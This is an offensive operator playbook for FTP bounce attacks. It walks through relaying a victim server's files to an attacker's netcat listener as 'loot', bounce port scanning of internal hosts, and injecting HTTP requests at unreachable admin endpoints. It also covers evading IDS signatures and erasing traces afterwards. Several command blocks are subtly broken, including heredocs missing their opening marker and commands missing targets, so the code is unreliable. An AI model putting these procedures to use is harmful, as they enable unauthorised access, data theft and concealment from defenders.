# FTP Bounce Field Playbook — Cross-Protocol Relay & FTP File Retrieval

## Technique: Preconditions and Target Selection

**When to use:** You have credentials to a "middle" FTP server that accepts third-party `PORT` destinations, and you need to reach a victim FTP server you cannot log into directly, or need a network path that only the middle server has.

| Requirement | Why it matters | Verify with |
|---|---|---|
| Valid creds on middle FTP server | You must `put`/`retr` the replay file | `ftp -n` → `USER`/`PASS` |
| Valid creds on victim FTP server | The replayed instruction file authenticates for you | Included in the instruction file |
| Middle server accepts third-party `PORT` | This is the vulnerable behaviour (proxy FTP / FTP bounce) | `nmap -Pn -p21 --script ftp-bounce` |
| Write access to a directory on the middle server | Host of the instruction file | `put` succeeds |
| Middle server has broader reach to victim | Bounce path is the only route to the data | `PORT`/`RETR` against victim returns `150`/`226` |
| Attacker host can bind a TCP port | Receives the relayed file | `nc -lvnp 2121` |

**Soft blockers:** daemons that enforce "PORT must name the same host" block the technique; noisy payloads may trip WAF/IDS signatures (e.g. `FTP:EXPLOIT:BOUNCE-ATTACK` on Juniper IPS). Embedded/legacy printers, NAS and appliance FTP daemons frequently still allow it.

## Technique: Confirming a Bounceable Middle Host

**When to use:** Before investing in a multi-stage relay, verify the middle server permits third-party `PORT` destinations.

```bash
# Scripted check of a candidate middle server
nmap -Pn -p21 --script ftp-bounce

# Direct bounce scan form
nmap -Pn -p80 -b user:pass@<middle-server>:21
```

Failure output means third-party `PORT` is refused — abort the relay plan for that host.

## Technique: Stand Up the Receiving Listener

**When to use:** Always, before the middle server relays anything. Any TCP sink works; it must be bound on the IP you will advertise in `PORT`.

```bash
nc -lvnp 2121 > loot.bin
# alternative
socat -u TCP-LISTEN:2121,fork - > loot.bin
```

Note the listener IP octets `A,B,C,D` and port `P`. Split the port: `p1 = P/256`, `p2 = P%256`.

## Technique: Build the Replay Instruction File

**When to use:** The middle server must act as an FTP *client* toward the victim. The file you upload contains the victim's-side command sequence, replayed by the middle server on your behalf.

**Preconditions:** the middle server reads the file with `RETR` and pipes it to the victim over its control connection; the victim must accept the `PASS`/`CWD`/`RETR` sequence that follows.

```bash
cat > instrs
PASS
CWD /path/inside/victim
TYPE I
PORT A,B,C,D,p1,p2
RETR secret.tar.gz
QUIT
EOF
```

Padding keeps the control channel open until `RETR` completes on picky daemons (large-window timing):

```bash
dd if=/dev/zero bs=1024 count=60 >> instrs
```

Use a high `PORT` port if the middle server refuses privileged ports, and move the listener to match.

## Technique: Triggering the Relay (Classic Proxy FTP)

**When to use:** You are logged into the middle server and have the instruction file staged in a writable directory.

```bash
ftp -n
put instrs
PORT A,B,C,D,0,21
RETR instrs
QUIT
EOF
```

**Preconditions:** `PORT` here names the *victim* FTP control port, not your own listener. The `RETR instrs` makes the middle server read the file and write it to that control connection.

**Verify:** the victim logs a login as the account in the instruction file; the transferred file lands in your listener as `loot.bin`.

## Technique: Cleanup

**When to use:** Immediately after capture — the instruction file contains working credentials and is a relay pivot left behind.

```bash
# on the middle server
delete instrs
```

Also close the `nc`/`socat` listener and rotate any credentials that were replayed.

## Technique: Bounce Port Scanning

**When to use:** You need to reach internal hosts and direct connections are filtered, but file relay to the victim is blocked.

```bash
nmap -Pn -p22,80,445 -b anonymous:@<middle-server>
```

`-b` supplies `<user>:<pass>@<server>`; the middle server performs the probe on your behalf. Restrict `-p` to the ports you actually care about to keep the middle server's logs and IDS noise low.

## Technique: Cross-Protocol Request Injection

**When to use:** You want the middle FTP server to speak HTTP (or any other TCP protocol) to a target you cannot reach directly — for example, hitting an admin endpoint or triggering a service action.

**Preconditions:** the target's protocol must be reachable from the middle server; the target must parse what the middle server sends; the middle server's `PORT` must accept the target's IP/port.

**Theory in four actions:**

1. Write the target-protocol request into a text file on the vulnerable server, using `0x0D 0x0A` line endings.
2. Optionally `REST X` to skip leading bytes (e.g. a required binary/image header) so the unwanted characters are never sent.
3. `PORT` to the arbitrary target IP and service port.
4. `RETR` the saved request file so its contents are written to the target's control/data connection.

**Build the request file (CRLF preserved):**

```bash
printf 'GET /admin HTTP/1.1\r\nHost: target\r\n\r\n' > req.bin
```

**Padding workarounds** for the common `Socket not writable` failure (the connection closes before the payload drains):

Repeat the request back-to-back until at least ~0.5 MB:

```bash
# posts.txt style: the same request concatenated many times
```

Fill the request with protocol-appropriate junk — for FTP, junk commands or repeated `RETR`; for HTTP, null bytes or filler lines:

```bash
# pad with nulls
dd if=/dev/zero bs=1024 count=512 >> req.bin
```

**Delivery sequence** (same middle server as above):

```
REST <offset>
PORT <target-ip>,<port>
RETR req.bin
```

## Technique: Pivoting the Listener Onto the Middle Server

**When to use:** The middle server enforces "PORT to same host" restrictions, or the file relay path is blocked but you have write/execute on the middle host.

Place your listener on the middle server itself and forward the captured file later:

```bash
# executed on the middle server
nc -lvnp 2121 > loot.bin
```

Then fetch it out through the middle server's normal FTP access, or copy it with whatever shell access you obtained.

## Technique: Relay Command Reference

| Command | Role in the relay | Notes |
|---|---|---|
| `PASS` | Victim-side authentication | Credentials live in the replayed file |
| `CWD` | Set victim-side directory | Path must exist on victim |
| `TYPE I` | Binary mode | Required for archives/binaries |
| `PORT A,B,C,D,p1,p2` | Direct the data channel | Core of the bounce; `p1 = P/256`, `p2 = P%256` |
| `REST X` | Offset the transfer | Use to skip unwanted leading bytes |
| `RETR` | Move the file / send the request | Two roles: pull victim file, or push request body |
| `QUIT` | Close the replay | Terminate the replayed session cleanly |

## Technique: Operational Safety Notes

- Keep the relayed instruction file minimal; every extra line is another chance to trip an IDS signature or desync the control channel.
- If the middle server drops the data connection early, increase padding (`dd` count) before assuming the victim refused.
- Prefer `TYPE I` and high `PORT` ports; both reduce failure modes on embedded daemons.
- Erase the instruction file and the captured loot from every host you touched, including your own listener directory.
- Protocol reference for `PORT` semantics and server-to-server transfer: RFC 959.
